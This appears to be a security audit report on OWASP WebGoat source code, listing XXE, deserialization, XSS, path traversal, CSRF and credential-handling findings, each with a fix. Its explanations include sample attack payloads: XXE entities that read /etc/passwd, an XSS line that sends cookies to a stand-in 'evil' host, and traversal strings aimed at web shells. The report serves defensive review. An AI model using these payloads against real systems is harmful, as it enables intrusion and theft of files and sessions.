### [HIGH] Insecure deserialization of untrusted XML via XStream (CVE-2013-7285 style RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:26-42`
- **CWE**: CWE-502
- **Evidence**:
```java
      XStream xstream = new XStream();
      xstream.setClassLoader(Contact.class.getClassLoader());
      xstream.alias("contact", ContactImpl.class);
      xstream.ignoreUnknownElements();
      Contact contact = null;

      try {
        if (!StringUtils.isEmpty(payload)) {
          payload =
              payload
                  .replace("+", "")
                  .replace("\r", "")
                  .replace("\n", "")
                  .replace("> ", ">")
                  .replace(" <", "<");
        }
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is fully attacker-controlled and is handed straight to `XStream.fromXML()` with **no type allow-list** (`allowTypes`/`addPermission`/`setupDefaultSecurity` with `NoTypePermission` is never applied). XStream resolves the concrete class named in the XML (e.g. `<contact class="…">` or any other element/attribute-specified type) and instantiates it reflectively, so an attacker can submit a gadget-chain payload that instantiates arbitrary classes on the classpath and triggers side effects in their setters/`readResolve()`/`toString()` — exactly the scenario described by the referenced CVE-2013-7285 (the `contact.getFirstName()` call at line 49 is the trigger point that fires the malicious payload). The only "protection" is a cosmetic string blacklist (removing `+`, CR/LF and `> `/` <` sequences) which does nothing to stop XML-based gadget payloads: the attacker can simply avoid those characters (e.g. use `<contact class="java.lang.ProcessBuilder">`, dynamic-proxy/`EventHandler` chains, or any `java.*`/`org.*` gadget available on the classpath) and still reach `fromXML()`. Impact is remote code execution in the application process (or at minimum denial of service / arbitrary object instantiation) with the privileges of the web application. The fix is to deny all types by default and explicitly allow only `ContactImpl` (e.g. `xstream.addPermission(NoTypePermission.NONE); xstream.allowTypes(new Class[]{ContactImpl.class}); xstream.allowTypesByWildcard(...)`) and to upgrade to a current XStream release.

### [LOW] Internal exception details returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:44,56`
- **CWE**: CWE-209
- **Evidence**:
```java
        return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
...
        return success(this).feedback("vulnerable-components.success").output(e.getMessage()).build();
```
- **Explanation**: Raw exception messages produced while parsing/deserializing attacker-supplied XML are echoed back in the HTTP response body. These messages typically leak internal class names, package structure, library versions and stack-trace fragments, which helps an attacker fingerprint the XStream version and available gadget classes to refine the deserialization attack above. Exception details should be logged server-side and replaced with a generic message in the response.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS — unsanitized user input written into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
if (XSS_PATTERN.test(field1)) {
  userSessionData.setValue("xss-reflected-5a-complete", "true");
  if (field1.toLowerCase().contains("console.log")) {
    return success(this)
        .feedback("xss-reflected-5a-success-console")
        .output(cart.toString())
        .build();
  } else {
    return success(this)
        .feedback("xss-reflected-5a-success-alert")
        .output(cart.toString())
        .build();
  }
} else {
  userSessionData.setValue("xss-reflected1-complete", "false");
  return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
}
```
- **Explanation**: The `field1` request parameter is concatenated verbatim into an HTML fragment that is returned as the assignment `output` and rendered by the client as HTML. No output encoding/escaping (e.g. OWASP Java Encoder, `HtmlUtils.htmlEscape`) is applied, so an attacker can inject arbitrary markup/script, e.g. `field1=<script>alert(document.cookie)</script>` or `<img src=x onerror=fetch('//evil/'+document.cookie)>`, which executes in the victim's origin when the crafted link `/CrossSiteScripting/attack5a?QTY1=1&...&field1=<payload>&field2=x` is visited. The `XSS_PATTERN` check is only a *lesson-scoring* gate, not a sanitizer: it merely decides success/failure feedback, and the `else` branch still emits the same unescaped `cart` string, so payloads that do not match the narrow regex (`<script>(console.log|alert)(...)</script>`) are still reflected and executed. Note also that `field2` is validated but never reflected, so the validation logic provides no protection whatsoever. Impact: session/cookie theft, CSRF-token exfiltration, and arbitrary actions in the authenticated user's session. (This is the intentionally vulnerable behavior of the WebGoat XSS lesson, but as shipped the endpoint itself is exploitable.)

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) Injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
    try {
      Comment comment = comments.parseXml(commentStr, false);
      if (fileContentsForUser.contains(comment.getText())) {
        comment.setText("Nice try, you need to send the file to WebWolf");
      }
      comments.addComment(comment, user, false);
```
- **Explanation**: The raw, attacker-controlled request body (`commentStr`, received with `consumes = ALL_VALUE`) is handed to an XML parser with the "safe/validate" flag explicitly set to `false`, i.e. DTD processing and external entity resolution are not disabled for this endpoint. A malicious client can POST a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the external entity, causing local file disclosure (`file:///...`), SSRF to internal hosts (`http://169.254.169.254/...` or `http://internal-host/`), or out-of-band exfiltration through an external DTD/`SYSTEM` identifier (the "blind" variant the lesson relies on). The parsed value is then reflected back into the response (`comment.getText()` is compared and echoed) and stored via `comments.addComment(...)`, so entity-expanded content can be observed by the attacker. The server-side XML parser must be hardened (disable DOCTYPE declarations and external general/parameter entities, disable external DTD loading, and set `FEATURE_SECURE_PROCESSING`) for this endpoint.

### [LOW] Path traversal via unsanitized username used in file path construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
    File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
    if (!targetDirectory.exists()) {
      targetDirectory.mkdirs();
    }
    try {
      Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
```
- **Explanation**: The username is concatenated directly into a filesystem path with no normalization or containment check. If a user can register/choose a username containing path separators or `..` sequences (e.g. `../../../../tmp`), the resulting `targetDirectory` escapes `webGoatHomeDirectory` and `secret.txt` is created/overwritten in an arbitrary directory writable by the application process. The path should be canonicalized and validated to remain under the configured home directory (e.g. `Paths.get(base).resolve("XXE").resolve(username).normalize()` plus a `startsWith(base)` check), and the username restricted to a safe character set.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection via unhardened StAX parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: `xml` is attacker-controlled comment content that is parsed by a default `XMLInputFactory`. By default, StAX parsers have `SUPPORT_DTD=true` and `IS_SUPPORTING_EXTERNAL_ENTITIES=true`, so a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<comment><message>&xxe;</message></comment>
```

is parsed with the external entity resolved, and the resolved content is copied into the `Comment` object that is subsequently returned to the client (or written to a log/DB). This yields arbitrary local file disclosure (CWE-611/CWE-73) and, with `http://`/`https://` system identifiers, server-side request forgery to internal hosts (CWE-918), plus denial of service via recursive entity expansion ("billion laughs").

The mitigation that is present is also ineffective even when `securityEnabled` is `true`: `XMLConstants.ACCESS_EXTERNAL_DTD` / `ACCESS_EXTERNAL_SCHEMA` are JAXP/JAXB properties, not the StAX controls that govern entity resolution in `XMLInputFactory`. The properties that actually matter for `XMLInputFactory` are `XMLInputFactory.SUPPORT_DTD` (must be `false`) and `XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES` (must be `false`), plus installing a restrictive `XMLResolver`; neither is set, so DTDs and external entities remain enabled on the "secure" path as well. In addition, the `JAXBContext`/`Unmarshaller` is created without `XMLConstants.FEATURE_SECURE_PROCESSING` enabled, so no secondary hardening applies.

Fix: set `xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)` and `xif.setProperty(XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false)`, register a no-op `XMLResolver`, and create the `JAXBContext` with `jaxb.properties` enabling secure processing — regardless of the `securityEnabled` flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection — external entity resolution left enabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
          comments.addComment(comment, user, false);
```
- **Explanation**: The attacker-controlled request body (`commentStr`) is handed to `comments.parseXml(commentStr, false)`. The second argument is the "secure" flag of `CommentsCache.parseXml(String, boolean)`; passing `false` means the parser is configured with DTD support and **without** disabling external general/parameter entities and without blocking external DTD/parameter-entity resolution. Any client that POSTs `Content-Type: application/xml` can therefore submit a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

and the parser will resolve the SYSTEM entity, reading local files (or reaching out to `http://`/`https://` URLs, enabling SSRF) and embedding their contents into the parsed `Comment` that is then stored and returned to the attacker via the attack result / comment listing. The `checkSolution()` logic (lines 83–93) confirms the intended impact: success is granted when the parsed text contains `usr`, `etc` or `var`, i.e. when local file disclosure succeeded. The endpoint must parse XML with external entity resolution disabled (e.g. `DocumentBuilderFactory` with `disallow-doctype-decl`/`external-general-entities=false`/`external-parameter-entities=false`, or `XMLConstants.FEATURE_SECURE_PROCESSING`).

### [MEDIUM] Internal stack trace disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (malformed XML, entity resolution errors, I/O errors from `file://`/`http://` entity targets) is caught and its full stack trace — including internal package names, class/method names, library versions, absolute file paths and the resolved entity URIs — is returned verbatim in the HTTP response body via `output(error)`. This gives an attacker detailed internal implementation information useful for fingerprinting the stack and crafting further attacks (and leaks server file paths). The response should contain only a generic error message, with details written to the server log instead.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
  @PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
  @ResponseBody
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
    String error = "";
    try {
      var comment = comments.parseXml(commentStr, false);
      comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts a raw request body of any content type (`consumes = ALL_VALUE`) and hands the attacker-controlled string straight to an XML parser (`comments.parseXml(commentStr, false)`) with no validation, no DOCTYPE rejection and no entity-expansion restrictions applied at this layer. The `false` flag explicitly selects the non-hardened parsing mode, so external entities/DTD processing are enabled. Any authenticated user can therefore POST a payload such as:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<comment><text>&xxe;</text></comment>
```
and the resolved entity content is echoed back in the parsed comment (and returned in the `success`/`failed` response output), yielding arbitrary local file disclosure on the server (e.g. `/etc/passwd`, credentials, `secret.txt`). The same mechanism enables SSRF (`SYSTEM "http://internal-host/..."`) and denial of service via entity expansion (billion laughs). The controller is the untrusted-input entry point that makes the parser reachable, so it must not pass raw user XML to a DTD/entity-permitting parser.

### [LOW] Full stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: On any parsing failure the complete server-side stack trace (class names, package structure, library versions, file paths and line numbers) is serialized into the HTTP response body. This leaks internal implementation details and dependency versions that help an attacker fingerprint the stack (e.g. the XML parser and its configuration) and refine further attacks, such as the XXE above. Only a generic error message should be returned to the client while details are logged server-side.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload allows arbitrary file write (Zip-Slip style)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
      var destinationDir = new File(fileLocation, username);
      destinationDir.mkdirs();
      // DO NOT use multipartFile.transferTo(), see
      // https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: The client-supplied `multipartFile.getOriginalFilename()` is used verbatim as the file name that is resolved against the destination directory. `Path.resolve()` performs no normalization or containment check, so a filename such as `../../../../tmp/evil.sh` (or `../../../webapps/ROOT/shell.jsp`) escapes `fileLocation/<username>` and writes the uploaded content to an arbitrary path on the server filesystem. `Files.deleteIfExists(destinationFile)` additionally allows the attacker to delete arbitrary existing files that the application process can write to. The impact is remote code execution if the write lands in a web-accessible/executable location (e.g. a JSP/webshell, a cron file, or an SSH authorized_keys file), or arbitrary file overwrite/deletion elsewhere. The fix is to strip any path components from the original filename (use only `Paths.get(name).getFileName()`), reject names containing separators or `..`, and resolve the final path while verifying it `startsWith(destinationDir.toPath().normalize())` before writing.

### [LOW] Internal server filesystem path disclosed to client
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63`
- **CWE**: CWE-200
- **Evidence**:
```java
    @RequestMapping(
        path = "/file-server-location",
        consumes = ALL_VALUE,
        produces = MediaType.TEXT_PLAIN_VALUE)
    @ResponseBody
    public String getFileLocation() {
      return fileLocation;
    }
```
- **Explanation**: This endpoint returns the absolute server-side directory used to store uploaded files. It is useful reconnaissance for an attacker who wants to target the path traversal above (knowing the base directory makes crafting relative `../` payloads trivial) and it leaks internal deployment details. The value should not be exposed to unauthenticated/unprivileged clients, or at minimum should be restricted to administrators.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path traversal / arbitrary local file disclosure through the `/files/**` static resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
  @Override
  public void addResourceHandlers(ResourceHandlerRegistry registry) {
    registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` pattern is mapped straight onto a raw filesystem directory (`file:///<webwolf.fileserver.location>/`) via Spring's `ResourceHttpRequestHandler`/`PathResourceResolver`. The request path is only lightly normalised (`StringUtils.cleanPath`) before being resolved relative to that base directory, and no explicit containment check (`isResourceUnderLocation`/`checkResource` semantics depend on the Spring version and on the trailing-slash/URL form of the location string built here). Traversal payloads such as `/files/../../../../etc/passwd`, `/files/%2e%2e%2f%2e%2e%2fetc/passwd`, or backslash variants on Windows escape the intended directory and are served verbatim by the container. Because the handler serves the raw file system, an attacker can read any file readable by the server process — e.g. `application.properties`/`application.yml` containing database credentials and mail-server secrets, private keys, or `/etc/passwd` — leading to full disclosure of server-side secrets. The same handler also exposes the entire WebWolf file-server directory (where uploaded attachments and e-mails are stored) without any per-file ownership/authorization check, so any authenticated user can read other users' uploaded content.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled on a state-changing application
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is turned off for the entire application while cookie-based session authentication (`formLogin`, `WEBWOLFSESSION` cookie) is in use. Any state-changing endpoint reachable by an authenticated user (e.g. uploading files, sending requests/emails, changing user settings, creating API keys) can be triggered by a third-party site: the attacker hosts a page with an auto-submitting form or an image/link pointing at the victim endpoint, and the victim's browser attaches the session cookie automatically. Because the `Origin`/`Referer` headers are never validated and no anti-CSRF token is required, a forged request from an attacker origin is processed as the victim. This also degrades the logout handler: with CSRF disabled, Spring Security accepts `GET /logout`, so an attacker can silently log the victim out (CWE-352 side effect).

### [MEDIUM] Passwords stored and compared in cleartext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-916
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all: the "encoded" password is the plaintext password, and `matches()` does a plain string comparison. Consequences: (1) any database/SQL-injection/backup leak of the `users` table immediately discloses every user password in cleartext, enabling credential-stuffing and account takeover against other systems where users reuse passwords; (2) because comparison is a simple equality check, the stored value is directly usable as the credential; (3) there is no salting, so identical passwords are visible as identical values. A slow, salted adaptive hash (bcrypt/scrypt/Argon2/PBKDF2) should be used instead.

### [MEDIUM] Unauthenticated access to state-changing POST endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `POST /files` and `POST /requests` are explicitly whitelisted for anonymous callers. These endpoints accept multipart file uploads and outbound message/email requests respectively. An unauthenticated attacker can therefore upload arbitrary content to the server (stored content, potentially served back to other users through the publicly readable `GET /files/**` matcher on line 40, giving a persistent stored-XSS / malware-hosting vector) and trigger outbound requests (spam / phishing mail sent from the server, resource exhaustion). The `GET /files/**` rule on line 40 further means the uploaded content is downloadable without authentication. If these endpoints are only meant to be exercised in a demo, they should at least be restricted to authenticated/role-checked users or to a dedicated demo account rather than fully anonymous.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Stack traces exposed to clients on every error
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, the default `/error` handling returns the full server-side exception stack trace (class names, package/framework versions, file paths, and often fragments of the failing request or SQL) in the HTTP response body to any unauthenticated or low-privileged user. This is classic information disclosure: it hands an attacker the internal implementation details, library versions and absolute filesystem paths needed to fingerprint vulnerable dependencies and craft targeted attacks. It should be `never` (or `on-param` at most) in a deployed profile, with details only logged server-side.

### [MEDIUM] Spring Boot Actuator `env` and `configprops` endpoints exposed with full details
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints publishes the entire resolved Spring `Environment` and the bound configuration properties to any client that can reach the management port/context. Even though Spring Boot sanitizes values whose keys look like secrets, the response still discloses the full configuration surface: internal hostnames/ports, the `webgoat.server.directory` filesystem path, the OAuth client-id, the keystore alias/type, dependency and build versions, and any property whose key does not match the sanitization patterns. Combined with the always-on stack traces above, this gives an attacker a precise map of the deployment. These endpoints should be restricted to a dedicated management port bound to loopback and protected by authentication/authorization, or not exposed at all.

### [LOW] Hardcoded default password for the SSL keystore
- **File**: `src/main/resources/application-webgoat.properties:13-15`
- **CWE**: CWE-798 / CWE-1188
- **Evidence**:
```
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
```
- **Explanation**: The keystore password falls back to the literal string `password` when the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set. If an operator enables TLS (`WEBGOAT_SSLENABLED=true`) without overriding the password, the private key material is protected only by a publicly known default shipped in the repository. Anyone who obtains the keystore file (it is bundled in the artifact) can then impersonate the server or decrypt TLS traffic. The deployment must fail closed when the password is unset rather than silently using a well-known default.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The login request is built with a static, plaintext password (`bm5nhSkxCXZkKRy4`) for the user `Jerry`, hardcoded directly in a publicly served JavaScript asset. Anyone who can fetch this static resource (or read the repository/bundle) obtains valid credentials for the `JWT/refresh/login` endpoint, allowing authentication as that account without any secret handling. The same value is reused for every browser that loads the page, so it must be treated as a compromised credential and rotated; credentials should never be shipped to the client at all.

### [MEDIUM] Authentication and refresh tokens persisted in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14, 22, 28, 31, 35, 38-39`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
...
headers_to_set['Authorization'] = 'Bearer ' + localStorage.getItem('access_token');
...
data: JSON.stringify({refresh_token: localStorage.getItem('refresh_token')})
```
- **Explanation**: Both the access token and the long-lived refresh token are stored in `localStorage`, which is readable and writable by any JavaScript running in the page origin. A single reflected/stored XSS, a malicious browser extension, or any injected third-party script can exfiltrate `refresh_token` and mint new access tokens for the user until the token expires or is revoked — turning a minor injection issue into full account takeover. The refresh token is additionally transmitted in the request body of `JWT/refresh/newToken`, and the code reads it from the wrong key (`localStorage.getItem('refreshToken')` vs. the stored `refresh_token`), so the intended rotation flow is broken and stale tokens are reused. Prefer `HttpOnly`, `Secure`, `SameSite` cookies for token transport and keep tokens out of script-accessible storage.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [MEDIUM] DOM-based XSS: untrusted server response injected into DOM via `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```javascript
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)

},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The bodies returned by the attack-form AJAX requests (`data.feedback` / `data.output`, see `onSuccessResponse` at line 119-121) are written straight into the DOM with jQuery's `.html()` sink, which parses and executes HTML/script content. The feedback/output strings are produced by the lesson endpoints and, in several lessons, are derived from attacker-supplied request data (e.g. stored-XSS/reflected-injection lessons where the payload is echoed back, or error messages that embed the submitted parameter). `removeSlashesFromJSON()` (line 164-169) additionally strips backslash escaping from the payload, restoring characters such as `<`, `>` and quotes that the server may have escaped for JSON transport, so the injected markup survives intact. Any user who submits a crafted payload therefore gets attacker-controlled `<script>`/event-handler markup executed in the WebGoat origin, giving access to the authenticated session (cookies, CSRF tokens) and to any other endpoint the victim can reach. The same pattern is used for the lesson body itself in `render()` (line 47: `this.$el.find('.lesson-content').html(this.model.get('content'))`), which is a second HTML-injection sink for server-supplied content. The fix is to render these values as text (`.text()`) or sanitize them (e.g. DOMPurify) before insertion.
